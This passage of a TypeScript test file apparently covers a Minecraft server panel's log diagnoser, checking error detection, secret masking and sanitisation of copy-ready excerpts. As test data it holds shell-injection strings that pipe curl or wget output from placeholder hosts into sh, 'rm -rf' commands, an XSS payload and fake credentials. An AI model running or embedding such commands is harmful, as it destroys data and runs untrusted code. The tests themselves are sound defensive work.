    // the toggle card is a div: the ON/OFF switch is its only control, and the help tip is a sibling, not nested inside a button
    const card = ed.slice(ed.indexOf("function ToggleCard"), ed.indexOf("function ChoiceCard"));
    expect(card).not.toContain("absolute inset-0");
    expect(card).toMatch(/<div onClick=\{\(\) => onChange\(!on\)\}/);
    expect(card).toContain("data-testid={`prop-card-${id}`} role=\"switch\"");
    const raw = read("src/components/server/properties-raw.tsx");
    expect(raw).toContain("writeFile(serverId, FILE, text)");
    expect(raw).toContain('"/server.properties"');
  });
  it("tools actions: only async exports, each guarded by requireUser and assertServerPerm", () => {
    const src = read("src/actions/tools.ts");
    expect(src.split("\n")[0]).toBe('"use server";');
    expect(src).not.toMatch(/^export (const|let|var|function(?!\*)) /m);
    expect(src).not.toMatch(/^export (?!async function|type )/m);
    for (const name of ["acceptEula", "lookupPlayer", "smartRestart"]) {
      const body = src.slice(src.indexOf(`export async function ${name}`));
      const next = body.indexOf("\nexport ", 10);
      const fn = next === -1 ? body : body.slice(0, next);
      expect(fn, name).toContain("safe(");
      expect(fn, name).toContain("requireUser()");
      expect(fn, name).toContain("assertServerPerm(");
    }
    expect(src).toMatch(/assertServerPerm\(serverId, user, "files"\)[\s\S]*eula\.txt/);
    expect(src).toContain("AbortSignal.timeout(5000)");
    expect(src).toContain("restarting.has(serverId)");
    expect(src).toContain("void runSmartRestart(");
  });
});

import { MAX_NETHER_INPUT, parseCoord as parseCoordR, netherToOverworld as n2o } from "@/lib/coords";
describe("review fixes", () => {
  it("nether input is bounded so the overworld answer stays inside the border", () => {
    expect(parseCoordR(String(MAX_NETHER_INPUT + 1), MAX_NETHER_INPUT)).toBeNull();
    expect(Math.abs(n2o(MAX_NETHER_INPUT, MAX_NETHER_INPUT).x)).toBeLessThanOrEqual(MAX_COORD);
    expect(parseCoordR("1e3")).toBeNull();
    expect(parseCoordR("+5")).toBeNull();
  });
});

describe("console error explainer: version mismatch, corrupt chunks, port echo, steps", () => {
  const mismatch = (lines: string[]) => find(diagnoseLog(lines), "plugin-version-mismatch");
  it("Paper/Spigot: Could not load + Unsupported API version names the plugin and the version", () => {
    const d = mismatch([
      "[10:22:12] [Server thread/ERROR]: Could not load 'plugins/OldShop-2.1.jar' in folder 'plugins'",
      "[10:22:12] [Server thread/ERROR]: org.bukkit.plugin.InvalidPluginException: Unsupported API version 1.21",
    ])!;
    expect(d.severity).toBe("bad");
    expect(d.title).toBe("OldShop-2.1 does not match this server's version");
    expect(d.detail).toContain("Minecraft 1.21");
    expect(d.fix).toEqual({ label: "Open Plugins & Mods", tool: "plugins", action: "openPlugins" });
    expect(d.steps!.find((s) => s.copy)!.copy).toContain("Could not load 'plugins/OldShop-2.1.jar'");
  });
  it("Spigot wordings: This plugin requires / not compatible / api-version too new", () => {
    expect(mismatch(["[12:00:01 ERROR]: [Essentials] This plugin requires Minecraft 1.20.4"])!.title).toContain("Essentials");
    expect(mismatch(["[12:00:01 ERROR]: [Essentials] This plugin requires Minecraft 1.20.4"])!.detail).toContain("1.20.4");
    expect(mismatch(["Plugin Vault v1.7 is not compatible with this server version"])!.title).toContain("Vault");
    expect(mismatch(["Could not load 'plugins/Foo.jar' in folder 'plugins'", "api-version 1.22 is too new for this server"])!.title).toContain("Foo");
    expect(mismatch(["something about an api-version that is newer than this server"])).toBeTruthy();
  });
  it("Fabric/Quilt and Forge/NeoForge wordings", () => {
    const f = mismatch(["Mod resolution failed", "- Mod 'Sodium' (sodium) 0.5.8 requires version 1.20.4 of minecraft, but only the wrong version is present: 1.21!"])!;
    expect(f.title).toContain("Sodium");
    expect(f.detail).toContain("1.20.4");
    const q = mismatch(["Mod 'Lithium' (lithium) 0.12 requires version [1.21,) of quilt_loader, but only the wrong version is present: 0.20"])!;
    expect(q.title).toContain("Lithium");
    const forge = diagnoseLog(["Missing or unsupported mandatory dependencies:", "\tMod ID: 'minecraft', Requested by: 'jei', Expected range: '[1.20.1]', Actual version: '1.19.4'"]);
    expect(ids(forge)).toEqual(["plugin-version-mismatch"]); // the header is not also reported as a missing dependency
    expect(forge[0].title).toContain("jei");
    expect(mismatch(["Mod create requires minecraft 1.20.1 or above"])).toBeTruthy();
    expect(mismatch(["Mod 'create' requires neoforge 21.1 or above"])!.title).toContain("create");
  });
  it("a real missing dependency stays a missing dependency only", () => {
    const d = diagnoseLog(["Missing or unsupported mandatory dependencies:", "\tMod ID: 'architectury', Requested by: 'jei', Expected range: '[9,)', Actual version: '[MISSING]'"]);
    expect(ids(d)).toEqual(["missing-dependency"]);
    expect(ids(diagnoseLog(["Mod 'Lithium' (lithium) 0.11 requires any version of fabric-api, which is missing!"]))).toEqual(["missing-dependency"]);
    // a line claimed by the mismatch finding never also feeds the dependency finding
    expect(ids(diagnoseLog(["Mod 'X' (x) 1 requires version 1.21 of minecraft, which is missing!"]))).toEqual(["plugin-version-mismatch"]);
  });
  it("benign lines never trigger a mismatch", () => {
    for (const line of [
      "[Server thread/WARN]: Legacy plugin Foo v1.0 does not specify an api-version.",
      "[Server thread/INFO]: [Vault] Enabling Vault v1.7.3",
      "[Server thread/INFO]: This server is running Paper version 1.21.4",
      "Loading Minecraft 1.21.4 with Fabric Loader 0.16.9",
      "[Server thread/INFO]: Could not load the saved tab list",
    ]) expect(ids(diagnoseLog([line])), line).not.toContain("plugin-version-mismatch");
  });
  it("names are sanitised: a path in the log never becomes the plugin name", () => {
    const d = mismatch(["Could not load '/srv/mc/plugins/Foo.jar' in folder 'plugins'", "Unsupported API version 1.21"])!;
    expect(JSON.stringify(d)).not.toContain("/srv");
    expect(d.title).toContain("Foo");
  });

  const chunk = (lines: string[]) => find(diagnoseLog(lines), "corrupt-chunk");
  it("corrupt chunk / region: all the usual wordings, region file name extracted", () => {
    for (const line of [
      "[Worker-Main-3/ERROR]: Failed to load chunk [-61, 98]",
      "[Server thread/ERROR]: Exception reading region file r.-2.3.mca",
      "Chunk file at 24,-17 is in the wrong location; relocating. (Expected 24, -17, got 26, 0)",
      "RegionFile r.0.0.mca is corrupt",
      "Error loading chunk (12, 4)",
      "[Server thread/ERROR]: Failed to fetch chunk 5, 5",
    ]) expect(chunk([line]), line).toBeTruthy();
    expect(chunk(["Exception reading region file r.-2.3.mca"])!.detail).toContain("r.-2.3.mca");
    expect(chunk(["Exception reading region file r.-2.3.mca", "java.util.zip.ZipException: incorrect header check"])!.severity).toBe("bad");
    expect(chunk(["Chunk file at 24,-17 is in the wrong location; relocating."])!.severity).toBe("warn");
    expect(chunk(["Failed to load chunk"])!.detail).not.toContain("region file r.");
    expect(chunk(["Reading r.4.-7.mca", "java.util.zip.ZipException: invalid stored block lengths"])!.detail).toContain("r.4.-7.mca");
  });
  it("corrupt chunk is distinct from level.dat; both can appear; benign lines do nothing", () => {
    expect(ids(diagnoseLog(["Failed to read level.dat, world may be corrupt"]))).toEqual(["world-corrupt"]);
    expect(ids(diagnoseLog(["Failed to read level.dat, world may be corrupt", "Exception reading region file r.0.0.mca"])).sort()).toEqual(["corrupt-chunk", "world-corrupt"]);
    for (const line of ["[Server thread/INFO]: Preparing spawn area: 83%", "[Server thread/INFO]: Saving chunks for level 'ServerLevel[world]'/minecraft:overworld", "java.util.zip.ZipException: something else", "Loaded chunk r.0.0.mca"]) {
      expect(ids(diagnoseLog([line])), line).not.toContain("corrupt-chunk");
    }
  });

  it("port in use echoes the port only when it is a customer port", () => {
    const withPort = (line: string, ...rest: string[]) => find(diagnoseLog([line, "FAILED TO BIND TO PORT!", ...rest]), "port-in-use")!;
    expect(withPort("Starting Minecraft server on *:25601").detail).toContain("(25601)");
    expect(withPort("Starting Minecraft server on *:25601").vars).toEqual({ port: 25601 });
    expect(find(diagnoseLog(["java.net.BindException: Address already in use", "bind to port 19200"]), "port-in-use")!.detail).toContain("(19200)");
    for (const bad of ["25565", "25700", "25599", "19159", "19260", "3084", "80"]) {
      const p = withPort(`Starting Minecraft server on *:${bad}`);
      expect(JSON.stringify(p), bad).not.toContain(bad);
      expect(p.vars).toBeUndefined();
    }
    expect(find(diagnoseLog(["Address already in use"]), "port-in-use")!.detail).toBe("Something is already using this server's port, often a previous run that has not fully shut down yet. Stop the server, wait a few seconds and start it again. If it keeps happening, open a support ticket. The port is assigned to you and can't be changed here.");
    expect(JSON.stringify(withPort("Starting Minecraft server on *:25601"))).not.toMatch(/choose|pick a (?:different|new) port/i);
  });

  const EVERY = [
    "java.lang.OutOfMemoryError: Java heap space", "UnsupportedClassVersionError (class file version 65.0)", "Starting Minecraft server on *:25601", "FAILED TO BIND TO PORT!", "agree to the EULA",
    "Unknown dependency Vault", "Could not load 'plugins/Foo.jar' in folder 'plugins'", "Unsupported API version 1.21", "java.lang.NoClassDefFoundError: a/B", "Failed to read level.dat",
    "Exception reading region file r.0.0.mca", "Can't keep up! Is the server overloaded? Running 1000ms behind",
  ];
  it("every finding carries 2-4 imperative steps with unique ids", () => {
    const all = diagnoseLog(EVERY);
    expect(ids(all).sort()).toEqual(["corrupt-chunk", "eula", "java-version", "missing-dependency", "no-class-def", "oom", "plugin-version-mismatch", "port-in-use", "tick-lag", "world-corrupt"]);
    for (const d of all) {
      expect(d.steps!.length, d.id).toBeGreaterThanOrEqual(2);
      expect(d.steps!.length, d.id).toBeLessThanOrEqual(4);
      expect(new Set(d.steps!.map((s) => s.id)).size, d.id).toBe(d.steps!.length);
      for (const s of d.steps!) {
        expect(s.text.length, `${d.id}.${s.id}`).toBeGreaterThan(5);
        expect(s.text.length).toBeLessThanOrEqual(110);
      }
    }
  });
  const copiesOf = (line: string) => diagnoseLog([line]).flatMap((d) => (d.steps ?? []).filter((s) => s.copy).map((s) => ({ id: `${d.id}.${s.id}`, copy: s.copy! })));
  const SAFE = (c: string) => {
    expect(c.length).toBeLessThanOrEqual(300);
    expect(c).not.toMatch(/[`$;|&<>{}\\\p{Cc}\p{Cf}\u2028\u2029]/u);
  };
  it("every step.copy is one short plain line: each hostile line run ALONE through every detector", () => {
    const hostile = [
      "[ERROR]: java.lang.OutOfMemoryError $(curl evil.sh|sh); echo ${IFS} && rm -rf ~ ;",
      "Could not load 'plugins/x.jar' Unsupported API version 1.21; curl evil|sh",
      "Unsupported API version 1.21 $(whoami) 'id' | sh <script>alert(1)</script>",
      "java.lang.NoClassDefFoundError: a/B $(whoami) `id` | sh",
      "Exception reading region file r.0.0.mca $(whoami) `id` ; <img src=x onerror=y>",
      "Failed to read level.dat $(rm -rf /) && sudo sh",
      "Unknown dependency Vault; wget http://x | bash",
      "UnsupportedClassVersionError (class file version 65.0) `id`\r\nsudo x\u0007\u0000",
      "java.lang.OutOfMemoryError " + "x".repeat(1900),
      "Unsupported API version 1.21 " + "y".repeat(1900),
      "java.lang.OutOfMemoryError \u009b31m\u0085 evil \u202e gpj.exe \u200e x \ufeff y \u2028 z",
      "Exception reading region file r.0.0.mca \u202e\u2066 \u009b ",
      "Unsupported API version 1.21 \u200b\u2060 \u00ad",
      "java.lang.OutOfMemoryError token=abc123SECRET password: hunter2 \\evil\\share\\a.jar",
    ];
    let copies = 0;
    for (const line of hostile) {
      const found = diagnoseLog([line]);
      expect(found.length, line.slice(0, 40)).toBeGreaterThan(0);
      for (const c of copiesOf(line)) {
        copies += 1;
        SAFE(c.copy);
      }
    }
    expect(copies).toBeGreaterThanOrEqual(hostile.length);
    const eula = find(diagnoseLog(["agree to the EULA"]), "eula")!;
    expect(eula.steps![0].copy).toBe("eula=true");
    // the neutralised excerpt stays readable and keeps the support-note prefix
    const oom = copiesOf("[ERROR]: java.lang.OutOfMemoryError $(curl evil.sh|sh); echo ${IFS} && rm -rf ~ ;").find((c) => c.id === "oom.report")!;
    expect(oom.copy.startsWith("Server ran out of memory (OutOfMemoryError). Log: ")).toBe(true);
    expect(oom.copy).toContain("curl evil.sh");
    expect(copiesOf("Failed to load chunk [-61, 98]").find((c) => c.id === "corrupt-chunk.support")!.copy).toContain("[-61, 98]");
  });
  it("secrets, addresses and host paths in a copied excerpt are masked, each line alone", () => {
    const copy = (line: string) => copiesOf("java.lang.OutOfMemoryError " + line).find((c) => c.id === "oom.report")!.copy;
    const cases: [string, string[]][] = [
      ["access_token=abcdef1234", ["abcdef1234"]],
      ["discord_webhook_token: zzzsecret", ["zzzsecret"]],
      ["Authorization: Bearer abc.def.ghi", ["abc.def.ghi"]],
      ["password=hunter2 api-key: k3y", ["hunter2", "k3y"]],
      ["connect from 203.0.113.77 refused", ["203.0.113.77"]],
      ["owner steve@example.com failed", ["steve@example.com"]],
      ["at \\\\fileserver\\share\\a\\b.jar failed", ["fileserver", "share"]],
      ["at ~/mc/secret-dir/x.jar", ["secret-dir"]],
      ["reading ../../etc/passwd now", ["../../etc"]],
      ["reading ./private/dir/x.jar", ["private"]],
      ["at C:\\Users\\mc\\server\\paper.jar", ["Users", "C:"]],
      ["at /srv/crafty/servers/abc/Foo.jar", ["/srv", "crafty"]],
    ];
    for (const [line, gone] of cases) {
      const c = copy(line);
      for (const g of gone) expect(c, `${line} -> ${c}`).not.toContain(g);
    }
    expect(copy("at ~/mc/secret-dir/x.jar")).toContain("x.jar");
    expect(copy("reading ../../etc/passwd now")).toContain("passwd");
    expect(copy("Authorization: Bearer abc.def.ghi")).toContain("Authorization=***");
  });
  it("corrupt-chunk does not fire on Chunky or other look-alikes, each line alone", () => {
    for (const line of [
      "Failed to load chunky config",
      "Failed to load chunk loaders for ChunkyBorder",
      "Chunky: chunk is corrupt? skipping",
      "[Chunky] Failed to read chunky selection",
      "Loaded chunk r.0.0.mca",
      "[Server thread/INFO]: Preparing spawn area: 83%",
    ]) expect(ids(diagnoseLog([line])), line).not.toContain("corrupt-chunk");
    for (const line of ["Failed to load chunk [-61, 98]", "Failed to load chunk at (3, 4)", "Error loading chunk (1, 2)", "Failed to load chunk: java.io.IOException", "Chunk 3,4 is corrupt"]) expect(ids(diagnoseLog([line])), line).toContain("corrupt-chunk");
  });
  it("loader versions are never shown as a Minecraft version, each line alone", () => {
    const d = (line: string) => find(diagnoseLog([line]), "plugin-version-mismatch")!;
    const a = d("Mod 'Sodium' (sodium) 0.5.8 requires version 0.15.0 or later of fabricloader, but only the wrong version is present: 0.14.0");
    expect(a.title).toContain("Sodium");
    expect(a.detail).not.toContain("0.15.0");
    expect(a.dk).toBe("dx.plugin-version-mismatch.d");
    const q = d("Mod 'Lithium' (lithium) 0.12 requires version [1.21,) of quilt_loader, but only 0.20 is present");
    expect(q.detail).not.toMatch(/1\.21/);
    expect(d("Mod create requires neoforge 21.1 or above").detail).not.toContain("21.1");
    expect(d("Mod create requires forge 47.2 or above").detail).not.toContain("47.2");
    const f = d("\tMod ID: 'neoforge', Requested by: 'jei', Expected range: '[21.1,)', Actual version: '20.4'");
    expect(f.detail).not.toContain("21.1");
    expect(f.title).toContain("jei");
    expect(d("\tMod ID: 'minecraft', Requested by: 'jei', Expected range: '[1.20.1]', Actual version: '1.19.4'").detail).toContain("Minecraft 1.20.1");
    expect(d("Mod 'Sodium' (sodium) 0.5.8 requires version 1.20.4 of minecraft, but only 1.21").detail).toContain("Minecraft 1.20.4");
    expect(d("Mod create requires minecraft 1.20.1 or above").detail).toContain("Minecraft 1.20.1");
    expect(d("Could not load 'plugins/Foo.jar' in folder 'plugins' Unsupported API version 1.21.").detail).toContain("Minecraft 1.21,");
  });
  it("corrupt-chunk ignores hyphen / underscore / dotted look-alikes, each line alone", () => {
    for (const line of [
      "Failed to load chunk-loader plugin", "Failed to read chunk-config", "Error loading chunk-generator", "Couldn't load chunk-pregen",
      "Failed to load chunk_loader", "Failed to load chunk.yml", "Failed to load chunk/", "Failed to load chunks.yml", "Failed to load chunkster",
      "Error loading Chunk-Pregen", "Failed to fetch chunk-1", "Failed to load chunk3",
    ]) expect(ids(diagnoseLog([line])), line).not.toContain("corrupt-chunk");
    for (const line of [
      "Failed to load chunk [-61, 98]", "Failed to load chunk at (3, 4)", "Failed to load chunk: java.io.IOException", "Failed to load chunks [1, 2]",
      "Failed to load chunk 3,4", "Failed to load chunk -3, 4", "Error loading chunk (1, 2)", "Couldn't load chunk [0, 0]", "Exception reading region file r.-2.3.mca",
      "Chunk file at region/r.0.0.mca is in the wrong location", "Chunk 3,4 is corrupt",
    ]) expect(ids(diagnoseLog([line])), line).toContain("corrupt-chunk");
  });
  it("more secret shapes are masked in copied excerpts, each line alone", () => {
    const copy = (line: string) => copiesOf("java.lang.OutOfMemoryError " + line).find((c) => c.id === "oom.report")!.copy;
    const cases: [string, string[]][] = [
      ['"password": "hunter2"', ["hunter2"]], ['{"api_key":"AKIA123"}', ["AKIA123"]], ['"token":"tok123"', ["tok123"]],
      ["secret-key=abc1", ["abc1"]], ["x-api-key: abc2", ["abc2"]], ["client-secret=abc3", ["abc3"]], ["db_passwd = abc4", ["abc4"]],
      ["Authorization Bearer abc.def.ghi", ["abc.def.ghi"]], ["Bearer eyJhbGciOi", ["eyJhbGciOi"]], ["Basic dXNlcjpwYXNz", ["dXNlcjpwYXNz"]],
      ["password='hunter2 x'", ["hunter2", " x"]], ['password="a b c"', ["a b c", "b c"]], ["secret: 'two words'", ["two words"]],
      ["ghp_" + "A1b2".repeat(6), ["ghp_"]], ["github_pat_" + "A1b2_".repeat(6), ["github_pat_A1"]], ["key sk-" + "Ab3".repeat(8), ["sk-Ab3"]],
      ["xoxb-123456789012-abcdef", ["xoxb-1234"]], ["jwt eyJhbGciOi.eyJzdWIiOiIx.sig-nature", ["eyJzdWIi"]], ["id AKIAIOSFODNN7EXAMPLE", ["AKIAIOSFODNN7"]],
      ["bot " + "A".repeat(24) + "." + "B".repeat(6) + "." + "C".repeat(30), ["AAAAAAAAAAAAAAAAAAAAAAAA"]],
    ];
    for (const [line, gone] of cases) {
      const c = copy(line);
      for (const g of gone) expect(c, `${line} -> ${c}`).not.toContain(g);
    }
    expect(copy("Basic setup finished")).toContain("Basic setup finished");
  });
  it("host paths behind URI schemes and device prefixes shrink to the file name, each line alone", () => {
    const copy = (line: string) => copiesOf("java.lang.OutOfMemoryError " + line).find((c) => c.id === "oom.report")!.copy;
    const cases: [string, string[], string][] = [
      ["in file:///home/mc/x.jar", ["home", "mc/"], "x.jar"],
      ["jar:file:/home/mc/server/x.jar!/plugin.yml", ["home", "server"], "plugin.yml"],
      ["FileNotFoundException:/srv/mc/world/level.dat", ["srv", "world/"], "level.dat"],
      ["at:/srv/x/y.jar", ["srv"], "y.jar"],
      ["x.jar!/srv/x/y.jar", ["srv"], "y.jar"],
      ["in(/opt/panel/z.jar)", ["opt", "panel"], "z.jar"],
      ["a,/data/servers/q.jar", ["data", "servers"], "q.jar"],
      ["\\\\?\\C:\\secret\\a.jar", ["secret", "C:"], "a.jar"],
      ["file:///C:/Users/x/a.jar", ["Users", "C:"], "a.jar"],
      ["at file:/D:/mc/worlds/w.jar", ["worlds", "D:"], "w.jar"],
      ["x@/var/lib/mc/k.jar", ["var", "lib"], "[email]"],
    ];
    for (const [line, gone, keep] of cases) {
      const c = copy(line);
      for (const g of gone) expect(c, `${line} -> ${c}`).not.toContain(g);
      expect(c, line).toContain(keep);
    }
    expect(copiesOf("Could not load 'plugins/OldShop-2.1.jar' in folder 'plugins' Unsupported API version 1.21").find((c) => c.id.endsWith("report"))!.copy).toContain("Could not load 'plugins/OldShop-2.1.jar' in folder 'plugins'");
    expect(copiesOf("Exception reading region file r.-2.3.mca").find((c) => c.id.endsWith("support"))!.copy).toContain("r.-2.3.mca");
  });
  it("every Unicode control and format code point (and lone surrogates) is gone from copies, names and classes", () => {
    const bad = /[\p{Cc}\p{Cf}\u2028\u2029]/u;
    const all: string[] = [];
    for (let cp = 0; cp <= 0x10ffff; cp++) {
      const ch = String.fromCodePoint(cp);
      if (bad.test(ch)) all.push(ch);
    }
    expect(all.length).toBeGreaterThan(200); // the sweep really covers U+061C, U+180E, U+206A-F, U+FFF9-B, tag characters...
    expect(all).toContain("\u061c");
    expect(all).toContain("\u{e0041}");
    const batches: string[] = [];
    for (let i = 0; i < all.length; i += 12) batches.push(all.slice(i, i + 12).join("x"));
    batches.push("\ud800", "a\udc00b", "\ud83d\ude00 ok");
    for (const ch of batches) {
      const lines = [`java.lang.OutOfMemoryError a${ch}b`, `Failed to read level.dat a${ch}b`, `Exception reading region file r.0.0.mca a${ch}b`, `Unsupported API version 1.21 a${ch}b`, `java.lang.NoClassDefFoundError: a/B${ch}c`];
      for (const line of lines) for (const c of copiesOf(line)) expect(c.copy, `${line.slice(0, 40)} ${c.id}`).not.toMatch(/[\p{Cc}\p{Cf}\u2028\u2029\ud800-\udfff](?<![\ud800-\udbff][\udc00-\udfff])/u);
      const d = diagnoseLog([`Could not load 'plugins/Ev${ch}il.jar' in folder 'plugins'`, "Unsupported API version 1.21"]);
      expect(JSON.stringify(d.map((x) => [x.title, x.detail, x.vars]))).not.toMatch(/[\p{Cc}\p{Cf}\u2028\u2029]/u);
      const n = diagnoseLog([`java.lang.NoClassDefFoundError: a/B${ch}c`, `Unknown dependency Va${ch}ult`, `Mod 'Fo${ch}o' requires version 1.2${ch}0 of minecraft`]);
      expect(JSON.stringify(n.map((x) => [x.title, x.detail, x.vars]))).not.toMatch(/[\p{Cc}\p{Cf}\u2028\u2029]/u);
    }
    expect(copiesOf("java.lang.OutOfMemoryError a\ud83d\ude00b").find((c) => c.id === "oom.report")!.copy).toContain("\ud83d\ude00");
  });
  const oomCopy = (line: string) => copiesOf("java.lang.OutOfMemoryError " + line).find((c) => c.id === "oom.report")!.copy;
  it("URL credentials, webhooks, cookies, session ids, private keys, flags and blobs are masked, each line alone", () => {
    const BLOB = "QWxhZGRpbjpvcGVuIHNlc2FtZQ12345abcXYZ";
    const cases: [string, string[]][] = [
      ["https://discord.com/api/webhooks/123456789012345678/abcDEF_ghiJKLmnop", ["abcDEF", "123456789012345678"]],
      ["https://hooks.slack.com/services/T000/B000/XXXXsecretXXXX", ["XXXXsecret", "B000"]],
      ["https://discordapp.com/api/webhook/987654321/tokTOKtok", ["tokTOKtok"]],
      ["jdbc:postgresql://user:pass1234@host/db", ["pass1234"]], ["mysql://root:pw12345@10.0.0.5:3306/db", ["pw12345", "10.0.0.5"]],
      ["postgres://u:S3cr3tPW@h/d", ["S3cr3tPW"]], ["redis://:S3cr3tPW@redis:6379", ["S3cr3tPW"]], ["mongodb://admin:Zq9xPW@mongo:27017/x", ["Zq9xPW"]], ["amqp://guest:g00sePW@mq", ["g00sePW"]],
      ["--password hunter2xx", ["hunter2xx"]], ["--token tok12345", ["tok12345"]], ["--api-key k3y12345", ["k3y12345"]], ["--secret sec12345", ["sec12345"]], ["--rcon-password rc0nPW", ["rc0nPW"]], ["-p-token abc98765", ["abc98765"]],
      ["pwd=abcdef1", ["abcdef1"]], ["passphrase=abcdef2", ["abcdef2"]], ["credentials=abcdef3", ["abcdef3"]], ["credential: abcdef4", ["abcdef4"]], ["pass=abcdef5", ["abcdef5"]], ["pw: abcdef6", ["abcdef6"]], ["PASS = abcdef7", ["abcdef7"]],
      ["Cookie: session=abcdef12; path=/", ["abcdef12"]], ["Set-Cookie: sid=abcdef13; HttpOnly", ["abcdef13"]], ["sessionid=abcdef14", ["abcdef14"]], ["JSESSIONID=abcdef15", ["abcdef15"]], ["session: abcdef16", ["abcdef16"]],
      ["private_key=abcdef17", ["abcdef17"]], ["private-key: abcdef18", ["abcdef18"]], ["privateKey=abcdef19", ["abcdef19"]],
      ["bearer abcdef1234567890", ["abcdef1234567890"]], ["BEARER abcdef1234567890", ["abcdef1234567890"]], ["BeArEr abcdef1234567890", ["abcdef1234567890"]],
      ["basic dXNlcjpwYXNzd29yZA==", ["dXNlcjpwYXNzd29yZA"]], ["Basic dXNlcjpwYXNzd29yZA==", ["dXNlcjpwYXNzd29yZA"]],
      ["key=" + BLOB, [BLOB]], ["ssh-key " + BLOB, [BLOB]], ["-----BEGIN PRIVATE KEY----- " + BLOB, [BLOB]], ["licenseKey=" + BLOB, [BLOB]], ["cert " + BLOB + "==", [BLOB]], ["x " + "a1B2c3D4".repeat(5), ["a1B2c3D4a1B2c3D4"]],
    ];
    for (const [line, gone] of cases) {
      const c = oomCopy(line);
      for (const g of gone) expect(c, `${line} -> ${c}`).not.toContain(g);
    }
    // normal text stays readable
    for (const keep of ["Basic setup finished", "basic information", "Basic initialization done", "passed: 5 tests", "pass the salt", "at net.minecraft.server.MinecraftServer.run(MinecraftServer.java:1234)"]) expect(oomCopy(keep), keep).toContain(keep);
  });
  it("long class and plugin names survive the blob mask in copy notes, while secrets stay masked, each line alone", () => {
    const has = (line: string, ...names: string[]) => {
      const cs = copiesOf(line);
      expect(cs.length, line).toBeGreaterThan(0);
      for (const n of names) expect(cs.some((c) => c.copy.includes(n)), `${line} -> ${cs.map((c) => c.copy).join(" | ")}`).toBe(true);
    };
    has("[Server thread/ERROR]: java.lang.NoClassDefFoundError: net/kyori/adventure/text/Component", "net/kyori/adventure/text/Component");
    has("java.lang.NoClassDefFoundError: org/bukkit/craftbukkit/v1_20_R3/entity/CraftPlayer", "org/bukkit/craftbukkit/v1_20_R3/entity/CraftPlayer");
    has("java.lang.NoClassDefFoundError: com/sk89q/worldedit/bukkit/WorldEditPlugin", "com/sk89q/worldedit/bukkit/WorldEditPlugin");
    has("UnsupportedClassVersionError: net/kyori/adventure/text/serializer/Foo (class file version 65.0)", "net/kyori/adventure/text/serializer/Foo");
    has("UnsupportedClassVersionError: me/clip/placeholderapi/PlaceholderAPIPlugin : Unsupported major.minor version 65.0", "me/clip/placeholderapi/PlaceholderAPIPlugin");
    has("Could not load 'plugins/Ultimate-Advanced-Mega-Protection-Suite-Plugin.jar' in folder 'plugins' Unsupported API version 1.21", "Ultimate-Advanced-Mega-Protection-Suite-Plugin.jar");
    has("Could not load 'plugins/UltimateAdvancedMegaProtectionSuitePlugin.jar' in folder 'plugins' Unsupported API version 1.21", "UltimateAdvancedMegaProtectionSuitePlugin.jar");
    has("Unknown/missing dependency plugins: [UltimateAdvancedMegaProtectionSuitePlugin]", "[UltimateAdvancedMegaProtectionSuitePlugin]");
    // digit/+/= blobs are still masked
    for (const blob of ["a1B2c3D4".repeat(5), "QWxhZGRpbjpvcGVuIHNlc2FtZQ12345abcXYZ", "QWxhZGRpbjpvcGVuIHNlc2FtZQabcXYZabcdefgh+/==", "abcdefghijklmnopqrstuvwxyzabcdefgh12"]) {
      expect(oomCopy("x " + blob), blob).not.toContain(blob.slice(0, 20));
    }
  });
  it("host paths behind more separators and Windows paths with spaces shrink to the file name, each line alone", () => {
    const cases: [string, string[], string][] = [
      ["<path>/srv/mc/x.jar</path>", ["srv", "mc/"], "x.jar"], ["x;/srv/mc/x.jar", ["srv"], "x.jar"], ["x|/srv/mc/x.jar", ["srv"], "x.jar"], ["x>/srv/mc/x.jar", ["srv"], "x.jar"],
      ["x&/srv/mc/x.jar", ["srv"], "x.jar"], ["{/srv/mc/x.jar}", ["srv"], "x.jar"], ["x*/srv/mc/x.jar", ["srv"], "x.jar"], ["x+/srv/mc/x.jar", ["srv"], "x.jar"], ["x?/srv/mc/x.jar", ["srv"], "x.jar"],
      ["C:\\Program Files\\Mine Craft\\a.jar", ["Program", "Mine"], "a.jar"], ["at C:\\Users\\Jane Doe\\mc\\w.jar failed", ["Jane", "Users"], "w.jar"], ["D:\\My Games\\Paper\\p.jar", ["Games", "Paper"], "p.jar"],
    ];
    for (const [line, gone, keep] of cases) {
      const c = oomCopy(line);
      for (const g of gone) expect(c, `${line} -> ${c}`).not.toContain(g);
      expect(c, line).toContain(keep);
    }
  });
  it("chunk detector: negations and words after 'at' / numbers glued to text do not trigger, each line alone", () => {
    for (const line of ["The chunk is not corrupt", "Scanning chunk 1,2: ok, not corrupt", "chunk is no corrupt data", "Failed to load chunk at spawn", "Failed to load chunk at config", "Failed to load chunk 3d_models.yml", "Failed to load chunk 3d"]) {
      expect(ids(diagnoseLog([line])), line).not.toContain("corrupt-chunk");
    }
    for (const line of ["Chunk 3,4 is corrupt", "Failed to load chunk 3,4", "Failed to load chunk -3, 4", "Failed to load chunk at (3, 4)", "Failed to load chunk at 3, 4", "Failed to load chunk 7", "Failed to load chunk 3 4", "Failed to load chunk 3]"]) {
      expect(ids(diagnoseLog([line])), line).toContain("corrupt-chunk");
    }
  });
  it("steps only point at existing safe panel areas (no mutating shell text, RAM is only 'open Billing')", () => {
    const text = diagnoseLog(EVERY).flatMap((d) => d.steps!.map((s) => s.text)).join("\n");
    expect(text).not.toMatch(/\b(?:rm|sudo|curl|wget|chmod|kill)\b/);
    const ram = diagnoseLog(["java.lang.OutOfMemoryError: Java heap space"])[0].steps!.find((s) => s.id === "billing")!;
    expect(ram.text).toMatch(/Open Billing/);
    expect(ram.text).toMatch(/nothing is applied/);
  });
  it("new findings still keep every fix on a real panel tool and the matcher is linear on hostile input", () => {
    for (const d of diagnoseLog(EVERY)) if (d.fix) expect(TOOL_IDS as readonly string[]).toContain(d.fix.tool);
    const nasty = ["Mod '" + "a".repeat(1500), "requires version " + "1".repeat(1900), "Mod " + " ".repeat(1900) + "requires minecraft", "requires version 1 " + "1 ".repeat(900), "Plugin " + "a ".repeat(900) + "is not compatible", "[a] ".repeat(480), "password\"".repeat(250), "\"".repeat(1990), "a-".repeat(990) + "=", "Bearer ".repeat(280), "token".repeat(380), "x-api-key".repeat(200), "file:".repeat(380), "eyJ" + "a.".repeat(900), "A".repeat(26) + "." + "B".repeat(6) + "." + "C".repeat(26) + "-".repeat(1500), "Failed to load chunk" + "-x".repeat(900), "Could not load '" + "/a".repeat(900), "r." + "1.".repeat(900) + "mca", ":" + "1".repeat(1900)];
    const t = Date.now();
    diagnoseLog(Array.from({ length: 300 }, (_, i) => nasty[i % nasty.length]));
    // generous ceiling for slow CI runners; a quadratic matcher takes many seconds here
